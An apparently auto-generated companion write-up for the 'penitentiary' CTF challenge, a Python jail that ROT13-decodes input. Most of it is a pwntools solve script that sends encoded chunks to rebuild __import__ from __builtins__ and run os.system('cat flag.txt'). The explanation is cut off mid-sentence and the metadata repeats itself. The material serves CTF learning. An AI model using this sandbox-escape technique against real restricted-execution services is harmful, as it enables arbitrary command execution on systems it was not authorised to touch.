# penitentiary

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-764BEA6A55AEF1E2`
> Repository: aymanbenayad/CTFLocal-ENSIAS-2026
> Original path: misc/penitentiary/solve/README.md
> Source: https://github.com/aymanbenayad/CTFLocal-ENSIAS-2026/blob/6ae0d27a4648397d2b4784a3ac4eb8da999f9e35/misc/penitentiary/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTFLocal ENSIAS 2026
**Difficulty:** 

## Description

Description: "nc HOST PORT" The file penitentiary.py was provided.

## Concept

Description: "nc HOST PORT" The file penitentiary.py was provided.

## Objective

Reproduce the documented solution for penitentiary and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Tools

netcat, python, pwntools, file

## Phases

### analysis: Writeup

This challenge is a Python jail that applies an encoded input mechanism. The program reads user input, decodes it using ROT13, and then executes it inside a restricted execution environment. The environment attempts to limit abuse by disabling common modules and functions such as file access, system interaction, dynamic imports, and direct execution, while enforcing a strict 30-character limit per input. However, access to a sanitized builtins dictionary is still preserved, which represents a cr

```python
import sys
from pwn import *
import codecs

context.log_level = "debug"

def solve():
    if len(sys.argv) > 1 and sys.argv[1] == "REMOTE":
        io = remote(sys.argv[2], int(sys.argv[3]))
    else:
        io = process(['python3', 'penitentiary.py'])

     #payload = "__builtins__.__dict__['__import__']('os').system('cat flag.txt')" 
    chunks = [
        "i=__builtins__['__import__']",
        "os=i('os')",
        "os.system('cat flag.txt')"
    ]

    for chunk in chunks:
        payload = codecs.encode(chunk, 'rot13')
        io.sendlineafter(b">> ", payload.encode())
        
    io.interactive()

if __name__ == "__main__":
    solve()
```

## Source

- Repository: `aymanbenayad/CTFLocal-ENSIAS-2026`
- Path: `misc/penitentiary/solve/README.md`
- Commit: `6ae0d27a4648397d2b4784a3ac4eb8da999f9e35`
- URL: https://github.com/aymanbenayad/CTFLocal-ENSIAS-2026/blob/6ae0d27a4648397d2b4784a3ac4eb8da999f9e35/misc/penitentiary/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
